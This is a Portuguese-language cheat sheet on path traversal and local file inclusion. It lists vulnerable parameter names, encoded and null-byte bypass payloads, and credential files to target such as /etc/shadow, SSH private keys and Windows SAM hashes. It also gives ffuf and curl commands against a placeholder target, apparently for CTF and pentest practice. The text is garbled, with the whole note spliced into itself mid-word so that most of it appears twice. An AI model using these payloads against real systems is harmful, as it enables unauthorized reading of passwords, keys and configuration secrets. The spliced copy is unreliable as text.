---
tipo: cheatsheet
categoria: web
ferramenta_tecnologia:
tags:
  - cheatsheet
criado:
  "{ date }":
atualizado:
  "{ date }":
status: rascunho
---

# Path Transversal

## Contexto de Uso
> Pense: "Qual parametro o ususario controla?"

## Como achar?
#### Encontre: 
*Downloads de arquivos*
```
file?, path?, download?, page?
?page=../../../etc/passwd
```
*Imagens*
```
image?, avatar?, media?, photo
```
*Templates, visualizações*
```
'template?, view?, page?
/api/v1/download/arquivo.pdf
```
*Outros*
```
upload de arquivos, download imagens, geração pdfs e templates
```

#### Descubra a origem e entenda a construção
```
1. Exemplo de contrução
path = UPLOAD_DIR + "/" + filename

2.Origem
Json, Cookie, valor da API

3. Commpreenda a diferença do que voçê envia para o que
   realmente e executado la
   - Passa por encode?
	- Nomrmalização?
	  - v
# Path Transversal

## Contexto de Uso
> Pense: "Qual parametro o ususario controla?"

## Como achar?
#### Encontre: 
*Downloads de arquivos*
```
file?, path?, download?, page?
?page=../../../etc/passwd
```
*Imagens*
```
image?, avatar?, media?, photo
```
*Templates, visualizações*
```
'template?, view?, page?
/api/v1/download/arquivo.pdf
```
*Outros*
```
upload de arquivos, download imagens, geração pdfs e templates
```

#### Descubra a origem e entenda a construção
```
1. Exemplo de contrução
path = UPLOAD_DIR + "/" + filename

2.Origem
Json, Cookie, valor da API

3. Commpreenda a diferença do que voçê envia para o que
   realmente e executado la
   - Passa por encode?
	- Nomrmalização?
	  - validação de extenção?

```



## Bypass famosos
```
1. normal ou caminho absoluto
?file=../../../etc/passwd   ?file=/etc/passwd   ?file=/etc/shadow
?file=..//..//..//etc/passwd   ?file=....//....//....//etc/passwd

2. URL encoding ou dounle endcode
?file=%2e%2e%2f%2e%2e%2fetc/passwd ?file=%2e%2e/..%2f..%2fetc/passwd
?file=..%2f..%2f..%2fetc/passwd ?file=%2e%2e%5c%2e%2e%5cwindows%5cwin.ini
?file=%2e%2e/..%252fetc%2fpasswd   (double encoding em proxies)

3. Null byte, PHP e java antigos
?file=../../../etc/passwd%00.jpg ?file=../../../etc/passwd%00
?file=../../../etc/passwd%00.txt ?file=..%2f..%2f..%2fetc%2fpasswd%00.jpg

4. Extenção de filtros
?file=../../../etc/passwd/.   ?file=../../../etc/passwd%20
?file=../../../etc/passwd.  ?file=../../../%2e%2e%2fetc/passwd%3f.jpg

5. Pesquise
```



## Quais arquivos procurar
#### Linux
```
# tenho root
/etc/passwd 
/etc/shadow

# Variaveis de ambiente
/proc/self/environ
/proc/self/cmdline

#Outros
/root/.ssh/id_rsa
/home/*/.ssh/authorized_keys
config.php
env

```

#### Windows
```
- `C:\Windows\win.ini`
- `C:\Windows\System32\config\SAM` (hashes)
- `C:\Windows\repair\SAM`
- `C:\inetpub\wwwroot\web.config`
- `C:\boot.ini`, `C:\Users\*\NTUSER.DAT`
```


## FFUF

##### `Fuzzing/LFI/LFI-Jhaddix.txt`

Lista "tudo em um": profundidade de `../`, null byte, double encoding, wrappers PHP, etc. (~1200 linhas)

```bash
ffuf -u "http://alvo/download?file=FUZZ" \
  -w SecLists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc 200 
  -fs <tamanho_resposta_erro> 
  //-fs (Opcional para filtrar respostas de erro)
```

##### `Fuzzing/LFI/LFI-gracefulsecurity-linux.txt`

Só paths de arquivos-alvo (Linux), sem prefixo de traversal. Combinar com profundidade variável.

```bash
seq 1 12 | sed 's#^#../#' | tr -d '\n' > /dev/null  # (exemplo manual, geralmente usa-se wordlist de profundidade)

ffuf -u "http://alvo/download?file=DEPTHFILE" \
  -w depths.txt:DEPTH \
  -w SecLists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt:FILE \
  -mc 200
```

_(onde `depths.txt` tem linhas tipo `../`, `../../`, `../../../`, etc. — pode gerar com `for i in $(seq 1 10); do printf '../%.0s' $(seq 1 $i); echo; done > depths.txt`)_

##### `Fuzzing/LFI/LFI-gracefulsecurity-windows.txt`

Mesma ideia, mas com paths típicos de Windows (`win.ini`, `boot.ini`, etc.)

```bash
ffuf -u "http://alvo/download?file=DEPTHFILE" \
  -w depths.txt:DEPTH \
  -w SecLists/Fuzzing/LFI/LFI-gracefulsecurity-windows.txt:FILE \
  -mc 200
```

#### `Discovery/Web-Content/burp-parameter-names.txt`

Pra descobrir o parâmetro vulnerável antes de saber que é LFI (ex: achar que existe `?file=`, `?page=`, `?doc=` escondido).

```bash
ffuf -u "http://alvo/index.php?FUZZ=test" \
  -w SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc 200 
  -fs: 
útil se você identificar um tamanho de resposta padrão estável.
  -ac:
tenta calibrar automaticamente resp comuns e reduzir ruído.  
  -fw:
pode ajudar se as respostas padrão tiverem uma contagem consistente de palavras.
  
__EXEMPLO__
GET /pt/1?file=/etc/passwd
GET /pt/1?path=/etc/passwd
GET /pt/1?filename=/etc/passwd
GET /pt/1?document=/etc/passwd
```

---

### Extras úteis
**Filtrar por tamanho de resposta
(muito comum precisar, já que erro 200 "falso positivo" é padrão):**
```bash
ffuf -u "http://alvo/download?file=FUZZ" -w LFI-Jhaddix.txt -mc 200 -fs 1234
```

**Múltiplas threads + delay (evitar rate limit em CTF presencial com rede compartilhada):**
```bash
ffuf -u "http://alvo/download?file=FUZZ" -w LFI-Jhaddix.txt -t 40 -p 0.1
```

**Confirmar manualmente com curl (sem normalização automática da barra):**
```bash
curl --path-as-is "http://alvo/download?file=../../../../etc/passwd"
```


## Tenho Acesso o que procurar??

- [[Linux - Locais Críticos]]
- [[Windows - Locais Crítivos]]

---
#cheatsheet #{{categoria}}
alidação de extenção?

```



## Bypass famosos
```
1. normal ou caminho absoluto
?file=../../../etc/passwd   ?file=/etc/passwd   ?file=/etc/shadow
?file=..//..//..//etc/passwd   ?file=....//....//....//etc/passwd

2. URL encoding ou dounle endcode
?file=%2e%2e%2f%2e%2e%2fetc/passwd ?file=%2e%2e/..%2f..%2fetc/passwd
?file=..%2f..%2f..%2fetc/passwd ?file=%2e%2e%5c%2e%2e%5cwindows%5cwin.ini
?file=%2e%2e/..%252fetc%2fpasswd   (double encoding em proxies)

3. Null byte, PHP e java antigos
?file=../../../etc/passwd%00.jpg ?file=../../../etc/passwd%00
?file=../../../etc/passwd%00.txt ?file=..%2f..%2f..%2fetc%2fpasswd%00.jpg

4. Extenção de filtros
?file=../../../etc/passwd/.   ?file=../../../etc/passwd%20
?file=../../../etc/passwd.  ?file=../../../%2e%2e%2fetc/passwd%3f.jpg

5. Pesquise
```



## Quais arquivos procurar
#### Linux
```
# tenho root
/etc/passwd 
/etc/shadow

# Variaveis de ambiente
/proc/self/environ
/proc/self/cmdline

#Outros
/root/.ssh/id_rsa
/home/*/.ssh/authorized_keys
config.php
env

```

#### Windows
```
- `C:\Windows\win.ini`
- `C:\Windows\System32\config\SAM` (hashes)
- `C:\Windows\repair\SAM`
- `C:\inetpub\wwwroot\web.config`
- `C:\boot.ini`, `C:\Users\*\NTUSER.DAT`
```


## FFUF

##### `Fuzzing/LFI/LFI-Jhaddix.txt`

Lista "tudo em um": profundidade de `../`, null byte, double encoding, wrappers PHP, etc. (~1200 linhas)

```bash
ffuf -u "http://alvo/download?file=FUZZ" \
  -w SecLists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc 200 
  -fs <tamanho_resposta_erro> 
  //-fs (Opcional para filtrar respostas de erro)
```

##### `Fuzzing/LFI/LFI-gracefulsecurity-linux.txt`

Só paths de arquivos-alvo (Linux), sem prefixo de traversal. Combinar com profundidade variável.

```bash
seq 1 12 | sed 's#^#../#' | tr -d '\n' > /dev/null  # (exemplo manual, geralmente usa-se wordlist de profundidade)

ffuf -u "http://alvo/download?file=DEPTHFILE" \
  -w depths.txt:DEPTH \
  -w SecLists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt:FILE \
  -mc 200
```

_(onde `depths.txt` tem linhas tipo `../`, `../../`, `../../../`, etc. — pode gerar com `for i in $(seq 1 10); do printf '../%.0s' $(seq 1 $i); echo; done > depths.txt`)_

##### `Fuzzing/LFI/LFI-gracefulsecurity-windows.txt`

Mesma ideia, mas com paths típicos de Windows (`win.ini`, `boot.ini`, etc.)

```bash
ffuf -u "http://alvo/download?file=DEPTHFILE" \
  -w depths.txt:DEPTH \
  -w SecLists/Fuzzing/LFI/LFI-gracefulsecurity-windows.txt:FILE \
  -mc 200
```

#### `Discovery/Web-Content/burp-parameter-names.txt`

Pra descobrir o parâmetro vulnerável antes de saber que é LFI (ex: achar que existe `?file=`, `?page=`, `?doc=` escondido).

```bash
ffuf -u "http://alvo/index.php?FUZZ=test" \
  -w SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc 200 
  -fs: 
útil se você identificar um tamanho de resposta padrão estável.
  -ac:
tenta calibrar automaticamente resp comuns e reduzir ruído.  
  -fw:
pode ajudar se as respostas padrão tiverem uma contagem consistente de palavras.
  
__EXEMPLO__
GET /pt/1?file=/etc/passwd
GET /pt/1?path=/etc/passwd
GET /pt/1?filename=/etc/passwd
GET /pt/1?document=/etc/passwd
```

---

### Extras úteis
**Filtrar por tamanho de resposta
(muito comum precisar, já que erro 200 "falso positivo" é padrão):**
```bash
ffuf -u "http://alvo/download?file=FUZZ" -w LFI-Jhaddix.txt -mc 200 -fs 1234
```

**Múltiplas threads + delay (evitar rate limit em CTF presencial com rede compartilhada):**
```bash
ffuf -u "http://alvo/download?file=FUZZ" -w LFI-Jhaddix.txt -t 40 -p 0.1
```

**Confirmar manualmente com curl (sem normalização automática da barra):**
```bash
curl --path-as-is "http://alvo/download?file=../../../../etc/passwd"
```


## Tenho Acesso o que procurar??

- [[Linux - Locais Críticos]]
- [[Windows - Locais Crítivos]]

---
#cheatsheet #{{categoria}}
